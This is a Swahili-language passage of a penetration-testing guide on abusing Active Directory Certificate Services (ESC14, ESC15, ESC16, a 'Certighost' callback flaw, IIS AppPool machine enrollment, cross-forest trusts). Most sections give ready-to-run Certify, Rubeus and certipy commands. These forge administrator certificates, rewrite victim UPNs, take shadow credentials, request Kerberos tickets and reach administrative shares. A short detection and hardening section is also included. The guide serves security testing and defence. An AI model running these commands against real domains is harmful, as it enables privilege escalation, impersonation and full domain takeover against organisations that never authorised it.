ESC14 inahusu udhaifu unaotokana na "ulinganishaji dhaifu dhahiri wa cheti", hasa kutokana na matumizi mabaya au usanidi usio salama wa sifa ya `altSecurityIdentities` kwenye akaunti za watumiaji au kompyuta za Active Directory. Sifa hii yenye thamani nyingi huwaruhusu wasimamizi kuhusisha wenyewe vyeti vya X.509 na akaunti ya AD kwa madhumuni ya uthibitishaji. Sifa hii inapojazwa, ulinganishaji huo dhahiri unaweza kubatilisha mantiki chaguomsingi ya ulinganishaji wa cheti, ambayo kwa kawaida hutegemea UPN au majina ya DNS katika SAN ya cheti, au SID iliyopachikwa katika kiendelezi cha usalama cha `szOID_NTDS_CA_SECURITY_EXT`.

Ulinganishaji "dhaifu" hutokea wakati thamani ya mfuatano inayotumiwa ndani ya sifa ya `altSecurityIdentities` kutambua cheti ni pana mno, ni rahisi kukisia, hutegemea sehemu za cheti zisizo za kipekee, au hutumia vipengele vya cheti vinavyoweza kughushiwa kwa urahisi. Mshambulizi akipata au kutengeneza cheti ambacho sifa zake zinalingana na ulinganishaji dhahiri dhaifu uliobainishwa kwa akaunti yenye upendeleo, anaweza kutumia cheti hicho kujithibitisha kama akaunti hiyo na kujifanya kuwa mtumiaji wa akaunti hiyo.

Mifano ya mifuatano ya ulinganishaji ya `altSecurityIdentities` ambayo huenda ikawa dhaifu ni pamoja na:

- Kulinganisha kwa kutumia Jina la Kawaida (CN) la Mada pekee: k.m., `X509:<S>CN=SomeUser`. Mshambulizi anaweza kupata cheti chenye CN hii kutoka kwenye chanzo kisicho salama sana.
- Kutumia Majina Tofauti ya Mtoaji (DN) au DN za Mada zilizo za jumla kupita kiasi bila sifa za ziada kama vile nambari mahususi ya mfululizo au kitambulisho cha ufunguo wa mada: k.m., `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Kutumia ruwaza nyingine zinazotabirika au vitambulishi visivyotumia kriptografia ambavyo mshambulizi anaweza kuvikidhi katika cheti anachoweza kupata kihalali au kughushi (ikiwa amehatarisha CA au amepata kiolezo chenye udhaifu kama ilivyo katika ESC1).

Sifa ya `altSecurityIdentities` hutumia miundo mbalimbali ya ulinganishaji, kama vile:

- `X509:<I>IssuerDN<S>SubjectDN` (hulinganisha kwa kutumia DN kamili za Mtoaji na Mada)
- `X509:<SKI>SubjectKeyIdentifier` (hulinganisha kwa kutumia thamani ya kiendelezi cha Kitambulisho cha Ufunguo wa Mada cha cheti)
- `X509:<SR>SerialNumberBackedByIssuerDN` (hulinganisha kwa nambari ya mfululizo, inayohusishwa kwa njia isiyo ya moja kwa moja na DN ya Mtoaji) - huu si muundo wa kawaida; kwa kawaida hutumika `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (hulinganisha kwa kutumia jina la RFC822, kwa kawaida anwani ya barua pepe, kutoka SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (hulinganisha kwa kutumia heshi ya SHA1 ya ufunguo ghafi wa umma wa cheti - kwa ujumla ni salama)

Usalama wa ulinganifu huu hutegemea vitambulishi vilivyo kwenye ulinganifu huo. Microsoft huainisha ulinganifu unaotegemea majina ya barua pepe au mada, ikijumuisha `X509:<RFC822>`, kuwa **dhaifu**. Katika hali ya Utekelezaji Kamili, cheti kisicho na ulinganifu thabiti hukataliwa; sasisho la usalama la Windows la Septemba 2025 liliondoa chaguo la kurudi kwenye hali ya Uoanifu. Kwa hivyo, ulinganifu dhaifu pekee si njia ya sasa ya kuiga utambulisho inayoweza kutegemewa. Kagua kiwango halisi cha viraka cha kidhibiti cha kikoa na tabia ya ulinganifu wa vyeti kabla ya kutathmini hali ya ulinganifu dhaifu. Ruhusa ya kuandika kwenye `altSecurityIdentities` ni kidokezo tofauti: mshambulizi aliye na cheti kinachoaminika kinachofaa anaweza kuongeza ulinganifu **thabiti** ulio wazi, kulingana na ruhusa zinazotumika na uthibitishaji wa cheti. Tazama [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) na [utafiti wa ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Hitilafu za uthibitishaji wa cheti pia zinahitaji uchunguzi: akaunti ya mlengwa iliyozimwa au nenosiri lililoisha muda wake linaweza kuzuia kuingia hata kama cheti chenyewe bado ni halali.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Hali ya Matumizi Mabaya

ESC14 hulenga **ulinganifu wa vyeti ulio wazi** katika Active Directory (AD), hasa sifa ya `altSecurityIdentities`. Sifa hii ikiwekwa (kwa makusudi au kutokana na usanidi usio sahihi), washambulizi wanaweza kuiga utambulisho wa akaunti kwa kuwasilisha vyeti vinavyolingana na ulinganifu huo.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Hali A: Mshambulizi Anaweza Kuandika kwenye `altSecurityIdentities`

 **Sharti la awali**: Mshambulizi ana ruhusa za kuandika kwenye sifa ya `altSecurityIdentities` ya akaunti lengwa, au ruhusa ya kumpa mtu ruhusa hiyo kwa kutumia mojawapo ya ruhusa zifuatazo kwenye kitu cha AD lengwa:  
- Kuandika sifa `altSecurityIdentities`  
- Kuandika sifa `Public-Information`  
- Kuandika sifa (zote)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Mmiliki*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Hali B: Mlengwa Ana Ulinganifu Dhaifu kupitia X509RFC822 (Barua pepe)

- **Sharti la awali la kihistoria/la masharti**: Mlengwa ana ulinganifu dhaifu wa X509RFC822 katika `altSecurityIdentities`, mshambulizi anaweza kuhariri sifa ya `mail` ya aliyejiandikisha, na kiolezo kinachofaa kinajumuisha barua pepe hiyo kwenye cheti cha uthibitishaji wa mteja bila ulinganishaji unaokinzana wa SID. Uthibitishaji pia unahitaji mazingira ambayo bado yanakubali ulinganifu dhaifu; hali ya Utekelezaji Kamili hukataa ulinganifu wa vyeti unaotegemea ulinganifu dhaifu pekee. Sifa ya `mail` inayoweza kuandikwa pekee ni kidokezo tu.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Hali C: Mlengwa Ana Ulinganifu wa X509IssuerSubject

- **Sharti la awali**: Mlengwa ana ulinganifu dhaifu ulio wazi wa X509IssuerSubject katika `altSecurityIdentities`. Mshambulizi anaweza kuweka sifa ya `cn` au `dNSHostName` kwenye mkuu mwathiriwa ili ilingane na mada ya ulinganifu wa X509IssuerSubject wa mlengwa. Kisha mshambulizi anaweza kujiandikisha kupata cheti kama mwathiriwa, na kutumia cheti hicho kujithibitisha kama mlengwa.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Hali D: Mlengwa Ana Ulinganifu wa X509SubjectOnly

- **Sharti la awali**: Lengo lina ramani ya wazi dhaifu ya X509SubjectOnly katika `altSecurityIdentities`. Mshambuliaji anaweza kuweka sifa ya `cn` au `dNSHostName` kwenye akaunti kuu ya mwathiriwa ili ilingane na mada ya ramani ya X509SubjectOnly ya lengo. Kisha, mshambuliaji anaweza kuomba cheti kama mwathiriwa na kutumia cheti hicho kujithibitisha kama lengo.
### <span class="translation-source-anchor" id="concrete-operations"></span>hatua mahususi
#### <span class="translation-source-anchor" id="scenario-a"></span>Hali A

Omba cheti kutoka kwa kiolezo cha cheti `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Hifadhi na ubadilishe umbizo la cheti

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Jithibitishe (kwa kutumia cheti)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Safisha (si lazima)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Kwa mbinu mahususi zaidi za mashambulizi katika hali mbalimbali, rejelea yafuatayo: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>Sera za Utumizi za EKUwu (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Maelezo

[Utafiti wa awali wa ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) unaeleza jinsi sera za utumizi zinazotolewa katika ombi la kiolezo cha V1 zinavyoweza kubatilisha Matumizi Yaliyoongezwa ya Ufunguo yaliyosanidiwa kwenye **CA inayotoa vyeti ambayo haijafanyiwa masasisho ya usalama**.<sup>[[15]](#references)</sup> Kiolezo kinachoweza kutumika pia kinahitaji kuwa kimechapishwa, kuruhusu uombaji wa cheti, kuruhusu sifa zinazohitajika za mada/ombi na kisiwe na sharti la idhini au saini linalozuia. Haki za kuomba cheti pekee hazithibitishi kuwa shambulizi limefanikiwa. Kutumia Certificate Request Agent kunaweza pia kutegemea kiolezo cha pili kinachofaa na vikwazo vya wakala wa uombaji; thibitisha hali ya masasisho ya usalama ya CA na matokeo ya utoaji wa cheti kabla ya kudai kuwa njia hiyo imewezekana.

### <span class="translation-source-anchor" id="abuse-7"></span>Matumizi Mabaya

[Hati za Certipy kuhusu kuongeza marupurupu](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) zina mifano ya kina zaidi ya matumizi.<sup>[[14]](#references)</sup>


Amri ya `find` ya Certipy inaweza kusaidia kutambua violezo vya V1 ambavyo huenda vikaathiriwa na ESC15 ikiwa CA haijafanyiwa masasisho ya usalama.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Hali A: Kujifanya mtu mwingine moja kwa moja kupitia Schannel

**Hatua ya 1: Omba cheti, ukiingiza Sera ya Utumizi ya "Client Authentication" na UPN ya mlengwa.** Mshambuliaji `attacker@corp.local` anamshambulia `administrator@corp.local` kwa kutumia kiolezo cha V1 cha "WebServer" (kinachoruhusu mwombaji kuweka mada).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: Kiolezo cha V1 kilicho hatarini, chenye chaguo la "Enrollee supplies subject".
- `-application-policies 'Client Authentication'`: Huongeza OID `1.3.6.1.5.5.7.3.2` kwenye kiendelezi cha Sera za Utumizi cha CSR.
- `-upn 'administrator@corp.local'`: Huweka UPN kwenye SAN ili kujifanya mtumiaji mwingine.

**Hatua ya 2: Jithibitishe kupitia Schannel (LDAPS) kwa kutumia cheti kilichopatikana.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Hali B: Uigaji wa PKINIT/Kerberos kupitia matumizi mabaya ya Wakala wa Usajili

**Hatua ya 1: Omba cheti kutoka kwa kiolezo cha V1 (chenye "Enrollee supplies subject"), ukiingiza Sera ya Programu ya "Certificate Request Agent".** Cheti hiki ni cha mshambulizi (`attacker@corp.local`) ili awe wakala wa usajili. Hakuna UPN iliyobainishwa kwa utambulisho wa mshambulizi mwenyewe hapa, kwa kuwa lengo ni uwezo wa uwakala.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: Huongeza OID `1.3.6.1.4.1.311.20.2.1`.

**Hatua ya 2: Tumia cheti cha "wakala" kuomba cheti kwa niaba ya mtumiaji lengwa mwenye upendeleo.** Hii ni hatua inayofanana na ESC3, ikitumia cheti kutoka Hatua ya 1 kama cheti cha wakala.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Hatua ya 3: Thibitisha utambulisho kama mtumiaji mwenye upendeleo ukitumia cheti cha "kwa niaba ya".**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Kiendelezi cha Usalama Kimezimwa kwenye CA (Kimataifa)-ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Maelezo

**ESC16 (Kupandisha Upendeleo Kupitia Kukosekana kwa Kiendelezi cha szOID_NTDS_CA_SECURITY_EXT)** hufafanua kuzimwa kwa kiendelezi cha SID cha **szOID_NTDS_CA_SECURITY_EXT** katika CA nzima. Hiki ni kiashiria cha usanidi, si uthibitisho kwamba cheti kinaweza kuthibitisha utambulisho kama akaunti nyingine. Uigaji pia unahitaji udhibiti wa sifa au ulinganishaji wa akaunti husika, kiolezo cha uthibitishaji wa mteja kinachoruhusu usajili, na njia ya ulinganishaji wa cheti inayokubaliwa na kidhibiti halisi cha kikoa au huduma. KDC iliyosasishwa katika hali ya Utekelezaji Kamili hukataa vyeti visivyo na kiendelezi cha SID isipokuwa viwe na ulinganishaji mwingine thabiti; utaratibu wa Kerberos wa UPN pekee hapa chini unatumika kwa KDC za zamani au zilizo katika hali ya uoanifu ambazo bado zinakubali ulinganishaji dhaifu. Tazama [mwongozo wa Microsoft kuhusu ulinganishaji na utekelezaji wa vyeti](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Unaweza pia kurejelea makala haya ili kupata maelezo zaidi kuhusu kanuni hiyo:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Matumizi Mabaya

Mfano ufuatao wa kihistoria wa Kerberos unaotumia UPN pekee unatokana na [nyaraka za ESC16 za Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Unahitaji KDC ambayo bado inakubali ulinganishaji dhaifu unaotokana nao; `StrongCertificateBindingEnforcement=1` si tena njia ya kubatilisha inayoungwa mkono baada ya sasisho la usalama la Windows la Septemba 9, 2025.<sup>[[14]](#references)</sup>

Kutambua ikiwa mazingira ya Huduma za Cheti za Active Directory (AD CS) yako hatarini kwa **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Hatua ya 1: Soma UPN ya awali ya akaunti ya mwathiriwa (Si lazima - kwa ajili ya kurejesha).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Hatua ya 2: Sasisha UPN ya akaunti ya mwathiriwa iwe `sAMAccountName` ya msimamizi lengwa.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Hatua ya 3: (Ikihitajika) Pata vitambulisho vya akaunti ya "mwathiriwa" (kwa mfano, kupitia Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Hatua ya 4: Omba cheti kama mtumiaji "mwathiriwa" kutoka kwa kiolezo cha uthibitishaji wa mteja ambacho akaunti inaweza kujiandikisha nacho (kwa mfano, "User") kwenye CA iliyosanidiwa kwa ESC16.** CA huacha kiendelezi cha usalama cha SID kwenye cheti kilichotolewa, lakini hili pekee halithibitishi kuwepo kwa ulinganishaji wa uthibitishaji unaoweza kutumika. Weka kigezo cha mazingira cha akiba ya vitambulisho vya Kerberos (amri ya shell):

```bash
export KRB5CCNAME=victim.ccache
```

Kisha omba cheti:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Hatua ya 5: Rejesha UPN ya akaunti ya "mwathiriwa".**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Hatua ya 6: Kwenye KDC ya zamani au ya hali ya uoanifu inayokubali ulinganifu huu dhaifu, thibitisha utambulisho kama msimamizi lengwa.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Ubadilishaji wa utambulisho kupitia callback ya LDAP/LSA chase ya Rogue (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Maelezo

**Certighost** hutumia **njia ya chase / callback ya uandikishaji wa AD CS** ambapo CA huamini sifa za ombi zinazotolewa na mwombaji ili kubaini utambulisho unaopaswa kuwekwa kwenye cheti kinachotolewa. Katika PoC ya umma, ombi lililoundwa kimakusudi linajumuisha:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: seva pangishi/IP inayodhibitiwa na mshambulizi ambayo CA itawasiliana nayo
- **`rmd`**: **jina la DNS la Kidhibiti Kikoa lengwa** la kujifanya kuwa

CA ikifuata chase hiyo, itaunganishwa na mshambulizi kupitia **SMB/LSA (`445`)** na **LDAP (`389`)**. Mshambulizi hutumia **akaunti halisi ya mashine** (ambayo kwa kawaida huundwa kupitia **`ms-DS-MachineAccountQuota`** ya chaguomsingi) ili kipindi cha callback kijithibitishe kama mkuu halali wa kikoa, lakini huduma hasidi hurudisha sifa za utambulisho za **DC lengwa** badala yake:

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Ikiwa CA **haihusishi kwa njia ya kriptografia utambulisho uliorudishwa na mkuu wa callback aliyethibitishwa**, inaweza kutoa cheti cha **Kidhibiti Kikoa** ingawa kipindi kilithibitishwa kwa kutumia akaunti ya mashine inayodhibitiwa na mshambulizi. Hili linafanya hitilafu hii iwe tofauti kidhahania na **Certifried**: badala ya kubadilisha sifa za AD kama vile `dNSHostName`, mshambulizi **hubadilisha data ya utambulisho wakati wa utatuzi wa callback ya CA**.<sup>[[2]](#references)</sup>

**Mahitaji muhimu ya awali:**

- **Vitambulisho vya kikoa** vya mtumiaji mwenye ruhusa za chini
- Uwezo wa **kuunda au kutumia tena akaunti ya kompyuta**
- Muunganisho wa mtandao kutoka kwa **CA** hadi kwenye **milango `389` na `445`** inayodhibitiwa na mshambulizi
- Njia ya ombi la CA iliyo hatarini / isiyosasishwa (sasisho la Microsoft la **Julai 14, 2026** liliongeza **uthibitishaji wa DC kwa `cdc`** pamoja na **ulinganishi wa SID iliyotatuliwa**)

Kisha **`.pfx`** inayotokana inaweza kutumiwa kwa **PKINIT**, na kutoa **`.ccache`** na, katika mtiririko wa PoC iliyochapishwa, **hashi ya NT ya DC lengwa**, ambayo kwa kawaida inatosha **kuteka kikamilifu kikoa**.

### <span class="translation-source-anchor" id="abuse-9"></span>Matumizi Mabaya

PoC ya umma huendesha kiotomatiki mnyororo mzima:<sup>[[1]](#references)</sup>

1. Unda au tumia tena **akaunti ya mashine** inayodhibitiwa na mshambulizi.
2. Washa **wasikilizaji hasidi wa LDAP na SMB/LSA** kwenye `389` na `445`.
3. Wasilisha ombi la cheti lenye sifa za **`cdc`** zinazodhibitiwa na mshambuliaji na sifa lengwa za **`rmd`** .
4. Iruhusu CA ijithibitishe kwa wasikilizaji hasidi kama akaunti ya mashine inayodhibitiwa, lakini ijibu utafutaji wa utambulisho kwa sifa za **DC lengwa** .
5. Pokea **cheti cha DC** kilichosainiwa na CA, kisha ukitumie kwa **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Alama muhimu za wakati wa utekelezaji kutoka PoC:

- `--listener <ip>`: chagua wazi IP ya callback inayotangazwa kwenye `cdc`
- `--computer-name <NAME$>`: tumia tena akaunti iliyopo ya mashine badala ya kuunda mpya

**Maelezo ya kiutendaji:**

- PoC inahitaji **root** kwa sababu inafunga **milango yenye upendeleo** `389` na `445`.
- Unyonyaji uliofanikiwa huhifadhi **DC `.pfx`** na **Kerberos `.ccache`** ndani ya mfumo.
- Kwa kuwa cheti kinaunganishwa na **akaunti ya Kidhibiti Kikoa**, hatua zinazofuata zinaweza kujumuisha **uthibitishaji wa Kerberos unaotumia cheti**, **DCSync**, na kutumia tena **NT hash ya mashine** iliyopatikana.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Usajili wa mashine wa IIS AppPool kwa Administrator wa mwenyeji huyohuyo

Pool ya IIS inayoendeshwa kama `ApplicationPoolIdentity` hutumia **akaunti ya kompyuta** ya mwenyeji wake kufikia rasilimali za mtandao. Kwa hiyo, utekelezaji wa msimbo kama `IIS AppPool\<POOL>` hubaki na ruhusa za chini kwenye tokeni ya ndani lakini unaweza kuwasilisha ombi la AD CS ambalo CA hulithibitisha kama `HOST$`; huku ni kuhamia kwa utambulisho wa nje, si uigaji wa tokeni wala kupandishwa kwa ruhusa za ndani kwa mtindo wa Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Mlolongo huu unahitaji mwenyeji wa IIS aliyejiunga na kikoa, Enterprise CA inayofikiwa kupitia RPC, kiolezo cha uthibitishaji wa mashine kilichochapishwa ambacho kompyuta ina ruhusa za kujisajili nacho, usaidizi wa PKINIT, na ufikivu wa KDC/SMB. Utambulisho maalum wa pool hubadilisha principal wa muunganisho wa nje, kwa hiyo thibitisha kwamba pool hutumia kweli `ApplicationPoolIdentity` kabla ya kudhani ni `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Usajili kwa kutumia ufunguo unaodhibitiwa na mshambuliaji

Tengeneza jozi ya funguo na CSR nje ya seva ya IIS na uhifadhi ufunguo binafsi. Wasilisha **CSR pekee** kutoka kwa worker aliyeathiriwa. [PoC ya Certi-Bhai ASPX](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) huanzisha `CertificateAuthority.Request`, huweka `CertificateTemplate:Machine`, huita `ICertRequest::Submit`, na kurejesha cheti kilichotolewa. Tumia mfuatano wa usanidi wa CA `CAHOST\CA-NAME`; kiolezo cha kawaida cha `Machine` huunda subject kutoka AD, kwa hiyo data ya subject/SAN iliyotolewa na mwombaji haihitajiki.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Unganisha cheti kilichorejeshwa na **ufunguo wake unaolingana uliohifadhiwa**. `certutil -MergePFX machine_cert.cer machine_cert.pfx` hufanya kazi tu pale Windows inapoweza tayari kuhusisha cheti na ufunguo binafsi unaofikika; kwa faili tofauti za PEM, unda PKCS#12 waziwazi:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Tumia PFX kwa PKINIT na uhifadhi TGT ya kompyuta iliyorejeshwa katika mfumo wa base64 badala ya kuiingiza mara moja:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self pamoja na kubadilisha huduma kwenye mwenyeji huyohuyo

S4U2Self huruhusu huduma kupata tiketi **kwa ajili yake yenyewe** iliyo na data ya uidhinishaji ya mtumiaji mwingine. Kwa kutumia TGT ya kompyuta, Rubeus inaweza kuomba tiketi hiyo kwa mtumiaji mwenye upendeleo, kubadilisha jina la huduma katika KRB-CRED iliyorejeshwa kuwa CIFS, na kuiingiza. Hii ndiyo mbinu ya ndani ya “kujigawia mwenyewe”: haihitaji S4U2Proxy wala ingizo la `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Tiketi iliyobadilishwa inaweza kutumiwa tu na huduma zilizo kwenye **akaunti/ufunguo uleule wa kompyuta** (hapa, CIFS kwenye `HOST`). Hii si tiketi ya Administrator inayoweza kutumiwa tena kwenye kompyuta nyingine za kikoa. Pia, matokeo yaliyoonyeshwa ni ufikiaji wa SMB/mfumo wa faili wenye upendeleo kama Administrator; kupata mchakato wa ndani wa `NT AUTHORITY\SYSTEM` bado kunahitaji hatua tofauti ya utekelezaji wa mbali.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Ugunduzi na uimarishaji wa usalama

- Kwenye CA, linganisha matukio ya Certification Services **4886** (ombi limepokelewa) na **4887** (limetolewa) ili kubaini maombi yasiyotarajiwa ya kiolezo cha `Machine` kutoka kwa akaunti za seva za IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- Kwenye DC, tukio la **4768** huwa na sehemu za cheti wakati uthibitishaji wa awali kwa cheti unapotumiwa; weka arifa kuhusu maombi yasiyo ya kawaida ya PKINIT TGT kwa akaunti za seva za wavuti. Kisha fuatilia maombi ya **4769** yanayohusisha utambulisho wa upendeleo unaoigwa na mwenyeji yuleyule. Kwa kuwa Rubeus `/altservice` hubadilisha jina la huduma la KRB-CRED upande wa mteja, usihitaji jina la huduma la 4769 upande wa DC liwe `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Chunguza `w3wp.exe` inapofikia sehemu za mwisho za CA RPC, uundaji usiotarajiwa wa ASPX, ufikiaji wa sehemu za kushiriki za usimamizi kwa uthibitishaji wa Kerberos, na shughuli za kutoa siri. Dhibiti ufikiaji wa tabaka la programu kwenye CA RPC/KDC/SMB inapowezekana, na uondoe ruhusa za usajili wa kompyuta au violezo vya uthibitishaji wa mashine ambavyo havihitajiki kiutendaji.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Kueleza Uvunjaji wa Misitu kwa Vyeti kwa Kutumia Kauli Tendwa

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Kuvunjwa kwa Uaminifu wa Misitu na CA Zilizodukuliwa

Usanidi wa **usajili katika misitu mbalimbali** umefanywa kuwa rahisi kiasi. **Cheti cha CA ya mizizi** kutoka kwenye msitu wa rasilimali **huchapishwa kwenye misitu ya akaunti** na wasimamizi, na vyeti vya **CA ya biashara** kutoka kwenye msitu wa rasilimali **huongezwa kwenye kontena za `NTAuthCertificates` na AIA katika kila msitu wa akaunti**. Ili kufafanua, mpangilio huu huipa **CA katika msitu wa rasilimali udhibiti kamili** juu ya misitu mingine yote ambayo inasimamia PKI yake. Ikiwa CA hii **itavamiwa na washambuliaji**, vyeti vya watumiaji wote katika misitu ya rasilimali na akaunti vinaweza **kughushiwa nao**, na hivyo kuvunja mpaka wa usalama wa msitu.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Ruhusa za Usajili Zinazotolewa kwa Wakuu wa Kigeni

Katika mazingira yenye misitu mingi, tahadhari inahitajika kuhusu CA za Biashara ambazo **huchapisha violezo vya vyeti** vinavyowaruhusu **Watumiaji Waliothibitishwa au wakuu wa kigeni** (watumiaji/makundi yaliyo nje ya msitu ambao CA ya Biashara ni mali yake) kupata **haki za usajili na uhariri**.\
Baada ya uthibitishaji kupitia uaminifu, AD huongeza **SID ya Watumiaji Waliothibitishwa** kwenye tokeni ya mtumiaji. Kwa hiyo, ikiwa kikoa kina CA ya Biashara yenye kiolezo kinachoruhusu **Watumiaji Waliothibitishwa kuwa na haki za usajili**, mtumiaji kutoka msitu tofauti anaweza **kujiandikisha katika kiolezo hicho**. Vivyo hivyo, ikiwa kiolezo **kinatoa waziwazi haki za usajili kwa mkuu wa kigeni**, basi **uhusiano wa udhibiti wa ufikiaji kati ya misitu huundwa**, na kumwezesha mkuu kutoka msitu mmoja **kujiandikisha katika kiolezo kutoka msitu mwingine**.

Hali zote mbili husababisha **kuongezeka kwa eneo la mashambulizi** kutoka msitu mmoja hadi mwingine. Mshambulizi anaweza kutumia vibaya mipangilio ya kiolezo cha cheti ili kupata mapendeleo ya ziada katika kikoa cha kigeni.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Hazibadilishwi: aniqfakhrul/CVE-2026-54121 PoC repository](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Uchambuzi wa kiufundi wa Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – Blogu ya SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
